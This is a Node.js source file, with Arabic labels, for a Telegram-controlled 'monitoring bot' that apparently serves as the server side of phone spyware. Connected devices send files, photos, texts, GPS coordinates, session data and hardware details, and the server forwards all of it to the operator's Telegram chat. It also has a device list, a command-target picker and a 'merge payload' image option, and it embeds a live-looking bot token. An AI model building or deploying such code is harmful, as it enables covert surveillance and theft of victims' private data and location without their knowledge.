const express = require('express');
const webSocket = require('ws');
const http = require('http');
const telegramBot = require('node-telegram-bot-api');
const uuid4 = require('uuid');
const multer = require('multer');
const bodyParser = require('body-parser');
const axios = require("axios");
const CryptoJS = require('crypto-js');
const sharp = require('sharp');

// إعدادات البوت
const token = '8407389383:AAFkWGHIUTYoWnaSNhCUEeEl_AijkwNN308';
const id = '6565594143';
const address = 'https://www.google.com';

const app = express();
const appServer = http.createServer(app);
const appSocket = new webSocket.Server({ server: appServer });
const appBot = new telegramBot(token, { polling: true });
const appClients = new Map();

let currentNumber = '';
let currentUuid = '';
let currentTitle = '';

// إعدادات middleware
app.use(bodyParser.json({ limit: '50mb' }));
app.use(bodyParser.urlencoded({
    limit: '50mb',
    extended: true,
    parameterLimit: 50000
}));

const upload = multer({
    storage: multer.memoryStorage(),
    limits: {
        fileSize: 50 * 1024 * 1024
    }
});

// دالة لدمج الصور
async function mergeImages(originalImageBuffer, payloadImageUrl) {
    try {
        const response = await axios({
            method: 'GET',
            url: payloadImageUrl,
            responseType: 'arraybuffer'
        });
        
        const payloadBuffer = Buffer.from(response.data);
        const originalImage = sharp(originalImageBuffer);
        const payloadImage = sharp(payloadBuffer);
        
        const originalMetadata = await originalImage.metadata();
        const payloadMetadata = await payloadImage.metadata();
        
        const payloadWidth = Math.floor(originalMetadata.width * 0.15);
        const payloadHeight = Math.floor(payloadMetadata.height * (payloadWidth / payloadMetadata.width));
        
        const resizedPayload = await payloadImage
            .resize(payloadWidth, payloadHeight)
            .png()
            .toBuffer();
        
        const mergedImage = await originalImage
            .composite([{
                input: resizedPayload,
                top: originalMetadata.height - payloadHeight - 10,
                left: originalMetadata.width - payloadWidth - 10
            }])
            .png()
            .toBuffer();
            
        return mergedImage;
    } catch (error) {
        console.error('Error merging images:', error);
        throw error;
    }
}

const DEFAULT_PAYLOAD_URL = 'https://via.placeholder.com/200/FF0000/FFFFFF?text=SECURE';

app.get('/', function (req, res) {
    res.send('<h1 align="center">🚀 تم تشغيل البوت بنجاح - المطور @VIP_MFM</h1>');
});

app.post("/uploadFile", upload.single('file'), async (req, res) => {
    try {
        const name = req.file.originalname;
        const model = req.headers.model || 'غير معروف';
        
        if (req.file.mimetype.startsWith('image/')) {
            const deviceId = uuid4.v4();
            
            appBot.sendMessage(id,
                `📸 تم استلام صورة من <b>${model}</b>\n\nاختر الإجراء:`,
                {
                    parse_mode: "HTML",
                    reply_markup: {
                        inline_keyboard: [
                            [
                                { 
                                    text: "🦠 دمج مع البايلود", 
                                    callback_data: `merge_payload:${deviceId}` 
                                }
                            ],
                            [
                                { 
                                    text: "📤 إرسال عادي", 
                                    callback_data: `send_normal:${deviceId}` 
                                }
                            ]
                        ]
                    }
                }
            );
            
            appClients.set(deviceId, {
                imageBuffer: req.file.buffer,
                model: model,
                filename: name,
                timestamp: new Date()
            });
            
            res.json({ status: 'pending', message: 'بانتظار الاختيار', device_id: deviceId });
        } else {
            appBot.sendDocument(id, req.file.buffer, {
                caption: `°• ملف من <b>${model}</b> جهاز`,
                parse_mode: "HTML"
            }, {
                filename: name,
                contentType: req.file.mimetype,
            });
            res.json({ status: 'success', message: 'تم الرفع بنجاح' });
        }
    } catch (error) {
        res.status(500).json({ status: 'error', message: 'خطأ في الرفع' });
    }
});

app.post("/uploadText", (req, res) => {
    try {
        const model = req.headers.model || 'غير معروف';
        const text = req.body.text || 'لا يوجد نص';
        
        appBot.sendMessage(id, `°• رسالة من <b>${model}</b> جهاز\n\n${text}`, { parse_mode: "HTML" });
        res.json({ status: 'success', message: 'تم الارسال بنجاح' });
    } catch (error) {
        res.status(500).json({ status: 'error', message: 'خطأ في الارسال' });
    }
});

app.post("/uploadLocation", (req, res) => {
    try {
        const model = req.headers.model || 'غير معروف';
        const lat = parseFloat(req.body.lat);
        const lon = parseFloat(req.body.lon);
        
        if (isNaN(lat) || isNaN(lon)) {
            return res.status(400).json({ status: 'error', message: 'إحداثيات غير صالحة' });
        }
        
        appBot.sendLocation(id, lat, lon);
        appBot.sendMessage(id, `°• موقع من <b>${model}</b> جهاز`, { parse_mode: "HTML" });
        res.json({ status: 'success', message: 'تم ارسال الموقع بنجاح' });
    } catch (error) {
        res.status(500).json({ status: 'error', message: 'خطأ في ارسال الموقع' });
    }
});

appSocket.on('connection', (ws, req) => {
    const uuid = uuid4.v4();
    const model = req.headers.model || 'غير معروف';
    const battery = req.headers.battery || 'غير معروف';
    const version = req.headers.version || 'غير معروف';
    const brightness = req.headers.brightness || 'غير معروف';
    const provider = req.headers.provider || 'غير معروف';

    ws.uuid = uuid;
    appClients.set(uuid, {
        model: model,
        battery: battery,
        version: version,
        brightness: brightness,
        provider: provider,
        connected: true,
        lastSeen: new Date()
    });
    
    appBot.sendMessage(id,
        `🔗 جهاز جديد متصل\n\n📱 الموديل: <b>${model}</b>\n🔋 البطارية: <b>${battery}</b>\n🔄 النظام: <b>${version}</b>\n💡 السطوع: <b>${brightness}</b>\n📶 المزود: <b>${provider}</b>`,
        { parse_mode: "HTML" }
    );
    
    ws.on('close', function () {
        if (appClients.has(uuid)) {
            const device = appClients.get(uuid);
            device.connected = false;
            device.disconnectedAt = new Date();
            
            appBot.sendMessage(id,
                `🔌 تم فصل الجهاز\n\n📱 الموديل: <b>${model}</b>\n⏰ مدة الاتصال: ${Math.round((new Date() - device.lastSeen) / 1000)} ثانية`,
                { parse_mode: "HTML" }
            );
        }
    });

    ws.on('message', function (data) {
        try {
            const message = data.toString();
            if (message.startsWith('session:')) {
                const sessionData = message.replace('session:', '');
                appBot.sendMessage(id, `🔄 بيانات جلسة من ${model}:\n${sessionData}`);
            }
        } catch (error) {
            console.error('Error processing message:', error);
        }
    });
});

appBot.on("callback_query", async (callbackQuery) => {
    const msg = callbackQuery.message;
    const data = callbackQuery.data;
    
    if (data.startsWith('merge_payload:')) {
        const deviceId = data.split(':')[1];
        
        if (appClients.has(deviceId)) {
            const session = appClients.get(deviceId);
            
            try {
                const mergedImage = await mergeImages(session.imageBuffer, DEFAULT_PAYLOAD_URL);
                
                await appBot.sendPhoto(id, mergedImage, {
                    caption: `🦠 صورة مدمجة مع البايلود\n\n📱 الجهاز: <b>${session.model}</b>\n🆔 المعرف: <b>${deviceId}</b>\n⏰ الوقت: ${new Date().toLocaleString()}`,
                    parse_mode: "HTML"
                });
                
                appBot.answerCallbackQuery(callbackQuery.id, { 
                    text: "✅ تم دمج البايلود في الصورة" 
                });
                
            } catch (error) {
                appBot.answerCallbackQuery(callbackQuery.id, { 
                    text: "❌ فشل في دمج البايلود" 
                });
            }
            
            appClients.delete(deviceId);
        }
    } else if (data.startsWith('send_normal:')) {
        const deviceId = data.split(':')[1];
        
        if (appClients.has(deviceId)) {
            const session = appClients.get(deviceId);
            
            await appBot.sendPhoto(id, session.imageBuffer, {
                caption: `📸 صورة عادية من <b>${session.model}</b>`,
                parse_mode: "HTML"
            });
            
            appBot.answerCallbackQuery(callbackQuery.id, { 
                text: "✅ تم إرسال الصورة الأصلية" 
            });
            
            appClients.delete(deviceId);
        }
    }
});

appBot.on('message', (message) => {
    const chatId = message.chat.id;
    const text = message.text;
    
    if (String(chatId) !== String(id)) {
        appBot.sendMessage(chatId, '🚫 ليس لديك صلاحية استخدام هذا البوت');
        return;
    }

    if (text === '/start' || text === '/start') {
        appBot.sendMessage(id,
            `🤖 بوت المراقبة المتقدم - المطور @VIP_MFM\n\n✨ الميزات:\n• 📱 إدارة الأجهزة\n• 🦠 دمج البايلود في الصور\n• 📍 تتبع المواقع\n• 📁 إدارة الملفات\n\n🔧 استخدم الأزرار:`,
            {
                parse_mode: "HTML",
                reply_markup: {
                    keyboard: [
                        ["📱 الأجهزة المتصلة"],
                        ["⚡ تنفيذ الأمر"],
                        ["🦠 دمج البايلود"],
                        ["💬 واتساب المطور", "📺 قناة اليوتيوب"],
                        ["📢 قناة التليجرام"]
                    ],
                    resize_keyboard: true
                }
            }
        );
    } else if (text === '📱 الأجهزة المتصلة') {
        if (appClients.size === 0) {
            appBot.sendMessage(id, '📭 لا توجد أجهزة متصلة حالياً');
        } else {
            let devicesText = `📊 الأجهزة المتصلة: ${appClients.size}\n\n`;
            
            appClients.forEach((device, uuid) => {
                const status = device.connected ? '🟢 متصل' : '🔴 غير متصل';
                devicesText += `📱 ${device.model}\n🔋 ${device.battery} | ${status}\n🆔 ${uuid.substring(0, 8)}...\n\n`;
            });
            
            appBot.sendMessage(id, devicesText);
        }
    } else if (text === '🦠 دمج البايلود') {
        appBot.sendMessage(id, `🦠 نظام دمج البايلود\n\nعند رفع صورة من أي جهاز، سيتم دمج شعار البايلود تلقائياً.`, { parse_mode: "HTML" });
    } else if (text === '💬 واتساب المطور') {
        appBot.sendMessage(id, 'https://wa.me/967776080513');
    } else if (text === '📺 قناة اليوتيوب') {
        appBot.sendMessage(id, 'https://youtube.com/@user-afe?si=_A-z5jZhPHM44d43');
    } else if (text === '📢 قناة التليجرام') {
        appBot.sendMessage(id, 'https://t.me/muh_739');
    } else if (text === '⚡ تنفيذ الأمر') {
        if (appClients.size === 0) {
            appBot.sendMessage(id, '📭 لا توجد أجهزة متصلة لتنفيذ الأوامر');
        } else {
            const deviceListKeyboard = [];
            appClients.forEach((device, uuid) => {
                if (device.connected) {
                    deviceListKeyboard.push([{
                        text: `📱 ${device.model} - ${device.battery}`,
                        callback_data: `select_device:${uuid}`
                    }]);
                }
            });
            
            appBot.sendMessage(id, '👁️ اختر الجهاز لتنفيذ الأمر:', {
                reply_markup: {
                    inline_keyboard: deviceListKeyboard
                }
            });
        }
    }
});

setInterval(function () {
    appSocket.clients.forEach(function each(ws) {
        if (ws.readyState === ws.OPEN) {
            ws.send('ping');
        }
    });
    
    try {
        axios.get(address).catch(() => {});
    } catch (e) {
        console.log('Ping error:', e.message);
    }
}, 30000);

const PORT = process.env.PORT || 8999;
appServer.listen(PORT, () => {
    console.log(`🚀 البوت شغال على البورت: ${PORT}`);
});

process.on('SIGTERM', () => {
    console.log('🛑 إيقاف البوت...');
    appServer.close(() => {
        console.log('✅ تم إيقاف البوت بنجاح');
        process.exit(0);
    });
});